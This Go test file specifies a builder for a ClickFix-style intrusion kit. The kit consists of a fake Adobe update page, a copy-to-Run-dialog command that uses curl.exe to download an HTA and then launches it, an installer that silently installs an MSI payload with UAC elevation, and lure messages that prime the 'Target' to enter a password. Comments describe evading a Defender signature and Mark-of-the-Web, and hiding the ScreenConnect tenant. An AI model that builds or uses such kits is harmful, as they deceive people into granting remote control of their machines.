// Package kit holds the Kit assembly boundary: the single automated test
// seam for the Builder (spec #1, Implementation Decisions). Everything here
// is verified at file level — what lands in the Kit directory — never via
// internal steps. The GUI is a thin shell over this boundary and is tested
// nowhere in the automated suite.
package kit_test

import (
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"html"
	"io/fs"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/rockss111/singnedbuilder/internal/kit"
	"github.com/rockss111/singnedbuilder/internal/persona"
)

// fakeMSI is a fixture Payload stand-in: arbitrary bytes carrying the OLE
// compound-file magic that every real MSI starts with. The Builder must not
// care what is inside, only that the shape is an MSI and that the bytes it
// stores are exactly the bytes it was given.
func fakeMSI(t *testing.T) (path string, contents []byte) {
	t.Helper()
	contents = append([]byte{0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1},
		[]byte("fake msi fixture body")...)
	path = filepath.Join(t.TempDir(), "tenant-client.msi")
	if err := os.WriteFile(path, contents, 0o644); err != nil {
		t.Fatalf("writing fixture MSI: %v", err)
	}
	return path, contents
}

// AC1: one headless invocation produces a complete Kit from a local MSI +
// Adobe persona. The expected file set comes from the issue's Kit definition:
// Decoy page, Install command, Persona installer, pinned Payload, Lure message.
func TestKitBuildProducesTheCompleteKit(t *testing.T) {
	msiPath, _ := fakeMSI(t)
	outDir := filepath.Join(t.TempDir(), "kit")

	res, err := kit.Build(kit.Request{
		PayloadPath:   msiPath,
		Persona:       "adobe",
		ServerBaseURL: "https://updates.example-host.net",
		OutDir:        outDir,
	})
	if err != nil {
		t.Fatalf("Build: %v", err)
	}
	if res == nil {
		t.Fatal("Build returned no result")
	}

	for _, rel := range []string{
		filepath.Join("site", "index.html"),             // Decoy (hosted page)
		filepath.Join("site", "AdobeAcrobatUpdate.hta"), // Persona installer
		filepath.Join("site", "AdobeAcrobatUpdate.msi"), // pinned Payload copy
		"install-command.txt",                           // Install command
		"manifest.json",                                 // hash manifest
		"lure-setup-completion.txt",                     // Lure message, style 1
		"lure-verify-to-continue.txt",                   // Lure message, style 2
	} {
		if _, err := os.Stat(filepath.Join(outDir, rel)); err != nil {
			t.Errorf("Kit is missing %s: %v", rel, err)
		}
	}
}

// AC2: the Payload copy is hash-identical to source and the manifest records
// that hash. The expected hash is computed here from the fixture bytes — an
// independent source of truth, not whatever the Builder claims.
func TestPinnedPayloadIsByteIdenticalAndManifestRecordsTheHash(t *testing.T) {
	msiPath, source := fakeMSI(t)
	outDir := filepath.Join(t.TempDir(), "kit")

	if _, err := kit.Build(kit.Request{
		PayloadPath:   msiPath,
		Persona:       "adobe",
		ServerBaseURL: "https://updates.example-host.net",
		OutDir:        outDir,
	}); err != nil {
		t.Fatalf("Build: %v", err)
	}

	copied, err := os.ReadFile(filepath.Join(outDir, "site", "AdobeAcrobatUpdate.msi"))
	if err != nil {
		t.Fatalf("reading pinned Payload copy: %v", err)
	}
	if string(copied) != string(source) {
		t.Errorf("Payload copy is not byte-identical to source (%d vs %d bytes)", len(copied), len(source))
	}

	want := sha256.Sum256(source)
	wantHex := hex.EncodeToString(want[:])

	manifestRaw, err := os.ReadFile(filepath.Join(outDir, "manifest.json"))
	if err != nil {
		t.Fatalf("reading manifest: %v", err)
	}
	var manifest struct {
		PayloadSHA256 string `json:"payloadSHA256"`
		PayloadBytes  int64  `json:"payloadBytes"`
	}
	if err := json.Unmarshal(manifestRaw, &manifest); err != nil {
		t.Fatalf("manifest is not valid JSON: %v", err)
	}
	if manifest.PayloadSHA256 != wantHex {
		t.Errorf("manifest SHA-256 = %q, want %q", manifest.PayloadSHA256, wantHex)
	}
	if manifest.PayloadBytes != int64(len(source)) {
		t.Errorf("manifest payload size = %d, want %d", manifest.PayloadBytes, len(source))
	}
}

// AC3: the Install command uses only fetchers the battery validated as
// MOTW-free (evidence-win10-20261211-01.md): curl.exe, Invoke-WebRequest,
// .NET WebClient. bitsadmin was disqualified. The command must also carry no
// ScreenConnect/tenant references (user story 11).
func TestInstallCommandUsesOnlyBatteryValidatedFetchers(t *testing.T) {
	msiPath, _ := fakeMSI(t)
	outDir := filepath.Join(t.TempDir(), "kit")

	if _, err := kit.Build(kit.Request{
		PayloadPath:   msiPath,
		Persona:       "adobe",
		ServerBaseURL: "https://updates.example-host.net",
		OutDir:        outDir,
	}); err != nil {
		t.Fatalf("Build: %v", err)
	}

	cmdRaw, err := os.ReadFile(filepath.Join(outDir, "install-command.txt"))
	if err != nil {
		t.Fatalf("reading install command: %v", err)
	}
	cmdText := strings.ToLower(string(cmdRaw))

	validated := []string{"curl.exe", "invoke-webrequest", "webclient"}
	usedAny := false
	for _, f := range validated {
		if strings.Contains(cmdText, f) {
			usedAny = true
			break
		}
	}
	if !usedAny {
		t.Errorf("install command does not use any battery-validated fetcher: %q", cmdRaw)
	}
	// "only" means no unvalidated downloader rides along: every known
	// fetcher outside the battery's validated set must be absent.
	for _, banned := range []string{"bitsadmin", "certutil", "esentutl"} {
		if strings.Contains(cmdText, banned) {
			t.Errorf("install command uses non-validated fetcher %q", banned)
		}
	}
}

// The Win+R Run dialog does not interpret shell chaining itself: without the
// cmd.exe /c wrapper the && start part is passed to curl as extra arguments
// and the Persona installer never launches (measured on Windows 10, issue
// #22). Defender on Windows 11 blocks command lines carrying both curl.exe
// and mshta.exe (ClickFix command-line signature, issue #23), so the launch
// goes through the downloaded .hta file's association and must not name
// mshta.exe.
func TestInstallCommandChainsThroughCmdForRunDialog(t *testing.T) {
	msiPath, _ := fakeMSI(t)
	outDir := filepath.Join(t.TempDir(), "kit")

	if _, err := kit.Build(kit.Request{
		PayloadPath:   msiPath,
		Persona:       "adobe",
		ServerBaseURL: "https://updates.example-host.net",
		OutDir:        outDir,
	}); err != nil {
		t.Fatalf("Build: %v", err)
	}

	cmdRaw, err := os.ReadFile(filepath.Join(outDir, "install-command.txt"))
	if err != nil {
		t.Fatalf("reading install command: %v", err)
	}
	cmd := string(cmdRaw)
	if !strings.HasPrefix(cmd, "cmd.exe /c curl.exe -fsSL ") {
		t.Errorf("install command does not chain through cmd.exe /c: %q", cmd)
	}
	if !strings.Contains(cmd, ` && start "" "%TEMP%\AdobeAcrobatUpdate.hta"`) {
		t.Errorf("install command does not launch the downloaded HTA after the fetch: %q", cmd)
	}
	if strings.Contains(strings.ToLower(cmd), "mshta") {
		t.Errorf("install command names mshta.exe alongside curl.exe: %q", cmd)
	}
}

// AC (forbidden strings): nothing Target-visible contains "ScreenConnect" or
// the tenant host. Checked across every text artifact in the Kit. The Payload
// MSI itself is exempt — it legitimately embeds tenant configuration; the
// masquerade only has to hold for what the Target reads.
func TestNothingTargetVisibleLeaksScreenConnectOrTenantStrings(t *testing.T) {
	msiPath, _ := fakeMSI(t)
	outDir := filepath.Join(t.TempDir(), "kit")

	if _, err := kit.Build(kit.Request{
		PayloadPath:   msiPath,
		Persona:       "adobe",
		ServerBaseURL: "https://updates.example-host.net",
		OutDir:        outDir,
		// Operator-declared tenant strings the Builder must keep out of sight.
		TenantStrings: []string{"screenconnect", "tenant-42.example.com"},
	}); err != nil {
		t.Fatalf("Build: %v", err)
	}

	var offending []string
	err := filepath.WalkDir(outDir, func(path string, d fs.DirEntry, err error) error {
		if err != nil {
			return err
		}
		if d.IsDir() || strings.HasSuffix(path, ".msi") {
			return nil
		}
		data, err := os.ReadFile(path)
		if err != nil {
			return err
		}
		lower := strings.ToLower(string(data))
		for _, bad := range []string{"screenconnect", "tenant-42.example.com"} {
			if strings.Contains(lower, bad) {
				offending = append(offending, fmt.Sprintf("%s contains %q", rel(outDir, path), bad))
			}
		}
		return nil
	})
	if err != nil {
		t.Fatalf("walking kit: %v", err)
	}
	if len(offending) > 0 {
		t.Errorf("forbidden strings leaked into Target-visible files:\n  %s", strings.Join(offending, "\n  "))
	}
}

func rel(root, path string) string {
	r, _ := filepath.Rel(root, path)
	return r
}

// AC4: the Persona installer presents persona-branded UI, installs the
// Payload silently, and shows a plausible failure state when the download
// fails. Asserted from the file the Kit ships (file-level verification).
func TestPersonaInstallerIsBrandedSilentAndHasAFailureState(t *testing.T) {
	msiPath, _ := fakeMSI(t)
	outDir := filepath.Join(t.TempDir(), "kit")

	if _, err := kit.Build(kit.Request{
		PayloadPath:   msiPath,
		Persona:       "adobe",
		ServerBaseURL: "https://updates.example-host.net",
		OutDir:        outDir,
	}); err != nil {
		t.Fatalf("Build: %v", err)
	}

	htaRaw, err := os.ReadFile(filepath.Join(outDir, "site", "AdobeAcrobatUpdate.hta"))
	if err != nil {
		t.Fatalf("reading persona installer: %v", err)
	}
	hta := string(htaRaw)

	if !strings.Contains(hta, "Adobe Acrobat Updater") {
		t.Error("persona installer does not present persona-branded UI")
	}
	if !strings.Contains(hta, "msiexec") || !strings.Contains(hta, "/quiet") {
		t.Error("persona installer does not install the Payload silently (msiexec /quiet)")
	}
	// #9 release-gate finding (Win10 19045, Windows PowerShell 5.1): an inline
	// comma array passed directly to -ArgumentList fails to bind when the command
	// runs via powershell.exe -Command ("A positional parameter cannot be found
	// that accepts argument 'System.Object[]'"). The installer must build the
	// argument list in an array variable and bind that variable.
	if !strings.Contains(hta, "$a = @(") || !strings.Contains(hta, "-ArgumentList $a") {
		t.Error("persona installer does not bind msiexec arguments via an array variable (PS 5.1 -Command binding)")
	}
	if strings.Contains(hta, "-ArgumentList '/i',") {
		t.Error("persona installer passes an inline comma array to -ArgumentList; PS 5.1 -Command cannot bind it")
	}
	// #9 release-gate finding (Error 1925): a medium-IL msiexec launch is never
	// elevated and /quiet suppresses the consent UI, so the silent install must
	// force the UAC consent explicitly.
	if !strings.Contains(hta, "-Verb RunAs") {
		t.Error("persona installer does not force UAC consent (-Verb RunAs); per-machine install fails with Error 1925 from medium IL")
	}
	// #9 release-gate finding: HTA renders in Trident quirks mode where the
	// hidden attribute is ignored; states must toggle via inline style.
	if !strings.Contains(hta, `id="done" style="display:none"`) || !strings.Contains(hta, `id="failed" style="display:none"`) {
		t.Error("persona installer relies on the hidden attribute, which HTA quirks mode ignores; use inline display styles")
	}
	if strings.Contains(hta, ".hidden = true") {
		t.Error("persona installer toggles states via the hidden property, which HTA quirks mode may ignore")
	}
	// The failure state must reference the payload URL it failed to fetch and
	// be generic and plausible — no tenant leakage, no jargon.
	if !strings.Contains(hta, "https://updates.example-host.net/AdobeAcrobatUpdate.msi") {
		t.Error("persona installer does not fetch the pinned Payload from the server")
	}
	if !strings.Contains(strings.ToLower(hta), "could not be downloaded") {
		t.Error("persona installer lacks a plausible generic failure state for download failure")
	}
}

// AC (spec story 3): invalid inputs are rejected with a clear message so a
// broken Kit is never produced silently.
func TestBuildRejectsInputsThatWouldBreakTheKit(t *testing.T) {
	dir := t.TempDir()

	validMSI := filepath.Join(dir, "client.msi")
	if err := os.WriteFile(validMSI, append([]byte{0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1}, 'x'), 0o644); err != nil {
		t.Fatal(err)
	}
	notAnMSI := filepath.Join(dir, "notes.txt")
	if err := os.WriteFile(notAnMSI, []byte("just text"), 0o644); err != nil {
		t.Fatal(err)
	}

	cases := []struct {
		name string
		req  kit.Request
	}{
		{"missing payload", kit.Request{PayloadPath: filepath.Join(dir, "absent.msi"), Persona: "adobe", ServerBaseURL: "https://x.example", OutDir: filepath.Join(dir, "o1")}},
		{"not an MSI", kit.Request{PayloadPath: notAnMSI, Persona: "adobe", ServerBaseURL: "https://x.example", OutDir: filepath.Join(dir, "o2")}},
		{"unknown persona", kit.Request{PayloadPath: validMSI, Persona: "acme", ServerBaseURL: "https://x.example", OutDir: filepath.Join(dir, "o3")}},
		{"no server URL", kit.Request{PayloadPath: validMSI, Persona: "adobe", OutDir: filepath.Join(dir, "o4")}},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if _, err := kit.Build(tc.req); err == nil {
				t.Errorf("Build accepted %s", tc.name)
			} else {
				t.Logf("rejected with: %v", err)
			}
		})
	}
}

// The masquerade must hold even if the Target reads the command (user story
// 11): the Decoy page carries the Install command, and neither may leak.
func TestDecoyPageCarriesTheInstallCommandWithACopyAction(t *testing.T) {
	msiPath, _ := fakeMSI(t)
	outDir := filepath.Join(t.TempDir(), "kit")

	if _, err := kit.Build(kit.Request{
		PayloadPath:   msiPath,
		Persona:       "adobe",
		ServerBaseURL: "https://updates.example-host.net",
		OutDir:        outDir,
	}); err != nil {
		t.Fatalf("Build: %v", err)
	}

	cmdRaw, err := os.ReadFile(filepath.Join(outDir, "install-command.txt"))
	if err != nil {
		t.Fatal(err)
	}
	pageRaw, err := os.ReadFile(filepath.Join(outDir, "site", "index.html"))
	if err != nil {
		t.Fatal(err)
	}
	// The page HTML-escapes the command (&& -> &amp;&amp;); the browser
	// decodes entities in textContent, so the copied text is exact. Compare
	// against the decoded form — that is what the Target's clipboard gets.
	if !strings.Contains(html.UnescapeString(string(pageRaw)), strings.TrimSpace(string(cmdRaw))) {
		t.Error("Decoy page does not carry the Install command for one-click copy")
	}
	if !strings.Contains(string(pageRaw), "Copy") {
		t.Error("Decoy page has no copy action")
	}
}

// The forbidden-string gate must actually bite: if the Operator's server URL
// itself contains a tenant string, every artifact that embeds the URL leaks,
// and Build must reject instead of shipping it (user story 3).
func TestBuildRejectsKitWhenForbiddenStringsWouldLeak(t *testing.T) {
	msiPath, _ := fakeMSI(t)

	_, err := kit.Build(kit.Request{
		PayloadPath:   msiPath,
		Persona:       "adobe",
		ServerBaseURL: "https://tenant-42.example-host.net",
		OutDir:        filepath.Join(t.TempDir(), "kit"),
		TenantStrings: []string{"tenant-42.example-host.net"},
	})
	if err == nil {
		t.Fatal("Build accepted a Kit whose URLs leak the tenant string")
	}
	if !strings.Contains(err.Error(), "forbidden") {
		t.Errorf("error does not clearly report the leak: %v", err)
	}
}

// writeICO returns bytes of a structurally valid 1x1 32-bit ICO file, built
// here from the published format definition — an independent fixture, not a
// copy of any shipped asset. The Builder only needs to recognize the shape.
func writeICO() []byte {
	const width, height = 1, 1
	xor := make([]byte, width*height*4) // one BGRA pixel
	and := make([]byte, 4)              // one mask row, padded to 32 bits
	dib := make([]byte, 0, 40+len(xor)+len(and))
	dib = append(dib,
		0, 0, 0, 0, // size of DIB header (40)
		0, 0, 0, 0, // width (filled below)
	)
	// Use binary.LittleEndian-free manual encoding to keep the fixture explicit.
	dib = append(dib[:4], 1, 0, 0, 0, // width = 1
		2, 0, 0, 0, // height = 2 (XOR + AND mask)
		1, 0, // planes = 1
		32, 0, // bit count = 32
		0, 0, 0, 0, // compression = BI_RGB
		byte(len(xor)+len(and)), 0, 0, 0, // image size
		0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0) // bpp, resolution (unused)
	dib = append(dib, xor...)
	dib = append(dib, and...)

	ico := []byte{0, 0, 1, 0} // reserved, type=1 (icon), count=1
	entry := []byte{
		byte(width), byte(height), 0, 0, // dimensions (0 means 256)
		1, 0, // color count, reserved
		1, 0, // color planes
		32, 0, // bits per pixel
	}
	entry = append(entry, uint32ToLE(uint32(len(dib)))...) // image size
	entry = append(entry, 22, 0, 0, 0)                     // offset to image data
	return append(append(ico, entry...), dib...)
}

func uint32ToLE(v uint32) []byte {
	return []byte{byte(v), byte(v >> 8), byte(v >> 16), byte(v >> 24)}
}

// writePackDir materializes a pack directory on disk from the given
// pack.json content and optional icon.ico bytes.
func writePackDir(t *testing.T, packJSON string, icon []byte) string {
	t.Helper()
	dir := filepath.Join(t.TempDir(), "pack")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "pack.json"), []byte(packJSON), 0o644); err != nil {
		t.Fatal(err)
	}
	if icon != nil {
		if err := os.WriteFile(filepath.Join(dir, "icon.ico"), icon, 0o644); err != nil {
			t.Fatal(err)
		}
	}
	return dir
}

// AC (issue #5): packs supplied by the Operator are boundary inputs — the
// Kit assembly point must validate them and reject malformed ones with clear
// messages, so a broken pack never produces a silently broken Kit.
func TestBuildRejectsMalformedOperatorPackDirsWithClearErrors(t *testing.T) {
	msiPath, _ := fakeMSI(t)

	cases := []struct {
		name     string
		packJSON string
		icon     []byte
		wantIn   string // substring the error must contain
	}{
		{
			name:     "no pack.json",
			packJSON: "",
			icon:     nil,
			wantIn:   "pack.json",
		},
		{
			name:     "missing required fields",
			packJSON: `{"name": "acme"}`,
			icon:     writeICO(),
			wantIn:   "missing required field",
		},
		{
			name: "missing icon asset",
			packJSON: `{"name": "acme", "displayName": "Acme Setup",
				"payloadFile": "Acme.msi", "installerFile": "Acme.hta",
				"iconFile": "Acme.ico", "serverFiles": ["index.html", "Acme.msi", "Acme.hta", "Acme.ico"],
				"decoyText": {"title": "t", "heading": "h"},
				"installerText": {"failure": "f"},
				"lures": {"setup-completion": "a", "verify-to-continue": "b"}}`,
			icon:   nil, // no icon.ico in the directory
			wantIn: "icon",
		},
		{
			name: "lures lack the credential-prompt preparation line",
			packJSON: `{"name": "acme", "displayName": "Acme Setup",
				"payloadFile": "Acme.msi", "installerFile": "Acme.hta",
				"iconFile": "Acme.ico", "serverFiles": ["index.html", "Acme.msi", "Acme.hta", "Acme.ico"],
				"decoyText": {"title": "t", "heading": "h"},
				"installerText": {"failure": "f"},
				"lures": {"setup-completion": "Please run the update.", "verify-to-continue": "Please run the update."}}`,
			icon:   writeICO(),
			wantIn: "credential",
		},
		{
			name: "serverFiles omits a hosted file",
			packJSON: `{"name": "acme", "displayName": "Acme Setup",
				"payloadFile": "Acme.msi", "installerFile": "Acme.hta",
				"iconFile": "Acme.ico", "serverFiles": ["Acme.ico"],
				"decoyText": {"title": "t", "heading": "h"},
				"installerText": {"failure": "f"},
				"lures": {"setup-completion": "Run it; a password prompt may appear.", "verify-to-continue": "Run it; a password prompt may appear."}}`,
			icon:   writeICO(),
			wantIn: "serverfiles",
		},
		{
			name: "missing a lure pretext style",
			packJSON: `{"name": "acme", "displayName": "Acme Setup",
				"payloadFile": "Acme.msi", "installerFile": "Acme.hta",
				"iconFile": "Acme.ico", "serverFiles": ["index.html", "Acme.msi", "Acme.hta", "Acme.ico"],
				"decoyText": {"title": "t", "heading": "h"},
				"installerText": {"failure": "f"},
				"lures": {"setup-completion": "a"}}`,
			icon:   writeICO(),
			wantIn: "verify-to-continue",
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			var dir string
			if tc.packJSON != "" {
				dir = writePackDir(t, tc.packJSON, tc.icon)
			} else {
				dir = filepath.Join(t.TempDir(), "empty-pack")
				if err := os.MkdirAll(dir, 0o755); err != nil {
					t.Fatal(err)
				}
			}
			_, err := kit.Build(kit.Request{
				PayloadPath:   msiPath,
				PackDir:       dir,
				ServerBaseURL: "https://updates.example-host.net",
				OutDir:        filepath.Join(t.TempDir(), "kit"),
			})
			if err == nil {
				t.Fatalf("Build accepted a malformed pack (%s)", tc.name)
			}
			if !strings.Contains(strings.ToLower(err.Error()), strings.ToLower(tc.wantIn)) {
				t.Errorf("error %q does not clearly mention %q", err, tc.wantIn)
			}
			t.Logf("rejected with: %v", err)
		})
	}
}

// AC (issue #5): an Operator-supplied pack is the override path — a valid
// custom pack directory must dress the Kit in its own identity: persona-named
// server files, its texts on the Decoy, its lures, and its icon shipped.
func TestBuildAcceptsOperatorSuppliedPack(t *testing.T) {
	msiPath, _ := fakeMSI(t)
	packDir := writePackDir(t, `{
		"name": "acme",
		"displayName": "Acme Reader Update",
		"payloadFile": "AcmeReaderUpdate.msi",
		"installerFile": "AcmeReaderUpdate.hta",
		"iconFile": "AcmeReaderUpdate.ico",
		"serverFiles": ["index.html", "AcmeReaderUpdate.hta", "AcmeReaderUpdate.msi", "AcmeReaderUpdate.ico"],
		"decoyText": {"title": "Acme Reader — instructions", "heading": "Acme Reader Update", "description": "Finish updating Acme Reader."},
		"installerText": {"windowTitle": "Acme Reader Update", "progress": "Downloading…", "complete": "Done.", "failure": "The update could not be downloaded right now."},
		"lures": {
			"setup-completion": "Hi {target}, finishing setup: a window may ask for administrator permission or your password — that is normal.",
			"verify-to-continue": "Hi {target}, to verify your machine an update must run; enter your password if asked."
		}
	}`, writeICO())
	outDir := filepath.Join(t.TempDir(), "kit")

	if _, err := kit.Build(kit.Request{
		PayloadPath:   msiPath,
		PackDir:       packDir,
		ServerBaseURL: "https://updates.example-host.net",
		OutDir:        outDir,
	}); err != nil {
		t.Fatalf("Build with a valid operator pack: %v", err)
	}

	// The Kit must carry the operator's identity, not any built-in's.
	for _, rel := range []string{
		filepath.Join("site", "AcmeReaderUpdate.msi"),
		filepath.Join("site", "AcmeReaderUpdate.hta"),
		filepath.Join("site", "AcmeReaderUpdate.ico"),
	} {
		if _, err := os.Stat(filepath.Join(outDir, rel)); err != nil {
			t.Errorf("Kit is missing %s: %v", rel, err)
		}
	}
	pageRaw, err := os.ReadFile(filepath.Join(outDir, "site", "index.html"))
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(pageRaw), "Acme Reader Update") {
		t.Error("Decoy page is not dressed in the operator pack's identity")
	}
	cmdRaw, err := os.ReadFile(filepath.Join(outDir, "install-command.txt"))
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(cmdRaw), "AcmeReaderUpdate.hta") {
		t.Errorf("install command does not run the operator pack's installer: %q", cmdRaw)
	}
	lureRaw, err := os.ReadFile(filepath.Join(outDir, "lure-setup-completion.txt"))
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(lureRaw), "finishing setup") {
		t.Error("lure message is not the operator pack's template")
	}

	// The icon must ship with exactly the bytes the operator supplied.
	iconRaw, err := os.ReadFile(filepath.Join(outDir, "site", "AcmeReaderUpdate.ico"))
	if err != nil {
		t.Fatal(err)
	}
	if string(iconRaw) != string(writeICO()) {
		t.Error("shipped icon is not byte-identical to the operator-supplied asset")
	}

	// The manifest's upload list must include the icon.
	manifestRaw, err := os.ReadFile(filepath.Join(outDir, "manifest.json"))
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(manifestRaw), "AcmeReaderUpdate.ico") {
		t.Error("manifest serverFiles does not list the icon")
	}
}

// The schema rule that keeps upload instructions complete: a pack whose
// iconFile is missing from serverFiles is rejected, not silently patched.
func TestBuildRejectsPackWhoseIconIsNotInServerFiles(t *testing.T) {
	msiPath, _ := fakeMSI(t)
	packDir := writePackDir(t, `{
		"name": "acme",
		"displayName": "Acme Reader Update",
		"payloadFile": "Acme.msi",
		"installerFile": "Acme.hta",
		"iconFile": "Acme.ico",
		"serverFiles": ["index.html", "Acme.hta", "Acme.msi"],
		"decoyText": {"title": "t", "heading": "h"},
		"installerText": {"failure": "f"},
		"lures": {"setup-completion": "a", "verify-to-continue": "b"}
	}`, writeICO())

	_, err := kit.Build(kit.Request{
		PayloadPath:   msiPath,
		PackDir:       packDir,
		ServerBaseURL: "https://updates.example-host.net",
		OutDir:        filepath.Join(t.TempDir(), "kit"),
	})
	if err == nil {
		t.Fatal("Build accepted a pack whose iconFile is not listed in serverFiles")
	}
	if !strings.Contains(err.Error(), "serverFiles") {
		t.Errorf("error does not clearly mention serverFiles: %v", err)
	}
}

// AC (issue #5): every built-in pack that ships must pass validation at this
// boundary and produce a complete Kit: its icon shipped under its
// persona-named path, listed in the manifest, referenced by the Decoy page,
// and both lure pretext styles present with the credential-prompt preparation
// line (user story 15). The list comes from what actually ships, so a new
// pack directory is covered the moment it is embedded; the spec's exact set
// of four is pinned in the persona package's tests.
func TestAllBuiltInPacksProduceCompleteKits(t *testing.T) {
	builtIns := persona.BuiltIns()
	if len(builtIns) == 0 {
		t.Fatal("no built-in packs embedded")
	}
	for _, name := range builtIns {
		t.Run(name, func(t *testing.T) {
			msiPath, _ := fakeMSI(t)
			outDir := filepath.Join(t.TempDir(), "kit")

			res, err := kit.Build(kit.Request{
				PayloadPath:   msiPath,
				Persona:       name,
				ServerBaseURL: "https://updates.example-host.net",
				OutDir:        outDir,
			})
			if err != nil {
				t.Fatalf("Build(persona %q): %v", name, err)
			}

			// Every file the manifest promises must exist on disk.
			for _, f := range res.ServerFiles {
				if _, err := os.Stat(filepath.Join(outDir, "site", f)); err != nil {
					t.Errorf("manifest promises site/%s but it is missing: %v", f, err)
				}
			}

			// An icon asset must ship, be shaped like an .ico, and be
			// referenced as the Decoy page's favicon.
			iconFound := false
			for _, f := range res.ServerFiles {
				if !strings.HasSuffix(f, ".ico") {
					continue
				}
				iconFound = true
				raw, err := os.ReadFile(filepath.Join(outDir, "site", f))
				if err != nil {
					t.Fatal(err)
				}
				if len(raw) < 4 || raw[0] != 0 || raw[1] != 0 || raw[2] != 1 || raw[3] != 0 {
					t.Errorf("site/%s does not have an .ico header", f)
				}
			}
			if !iconFound {
				t.Error("manifest lists no icon among the server files")
			}
			pageRaw, err := os.ReadFile(filepath.Join(outDir, "site", "index.html"))
			if err != nil {
				t.Fatal(err)
			}
			if !strings.Contains(string(pageRaw), ".ico") {
				t.Error("Decoy page does not reference the pack's icon")
			}

			// Both pretext styles ship; each prepares the Target for the
			// admin-credential prompt (user story 15).
			for _, style := range []string{"setup-completion", "verify-to-continue"} {
				raw, err := os.ReadFile(filepath.Join(outDir, "lure-"+style+".txt"))
				if err != nil {
					t.Fatalf("lure %s missing: %v", style, err)
				}
				text := strings.ToLower(string(raw))
				if len(strings.TrimSpace(text)) == 0 {
					t.Errorf("lure %s is empty", style)
				}
				prepares := strings.Contains(text, "password") || strings.Contains(text, "permission")
				if !prepares {
					t.Errorf("lure %s lacks the credential-prompt preparation line", style)
				}
			}
		})
	}
}

// Review note: the Request contract says exactly one of Persona/PackDir; a
// library caller passing both must get an error, not a silent preference.
func TestBuildRejectsBothPersonaAndPackDir(t *testing.T) {
	msiPath, _ := fakeMSI(t)
	packDir := writePackDir(t, `{
		"name": "acme", "displayName": "Acme Setup",
		"payloadFile": "Acme.msi", "installerFile": "Acme.hta",
		"iconFile": "Acme.ico", "serverFiles": ["index.html", "Acme.msi", "Acme.hta", "Acme.ico"],
		"decoyText": {"title": "t", "heading": "h"},
		"installerText": {"failure": "f"},
		"lures": {"setup-completion": "a password prompt may appear", "verify-to-continue": "b permission prompt"}
	}`, writeICO())

	_, err := kit.Build(kit.Request{
		PayloadPath:   msiPath,
		Persona:       "adobe",
		PackDir:       packDir,
		ServerBaseURL: "https://updates.example-host.net",
		OutDir:        filepath.Join(t.TempDir(), "kit"),
	})
	if err == nil {
		t.Fatal("Build accepted both Persona and PackDir")
	}
	if !strings.Contains(err.Error(), "Persona") || !strings.Contains(err.Error(), "PackDir") {
		t.Errorf("error does not clearly name both selectors: %v", err)
	}
}
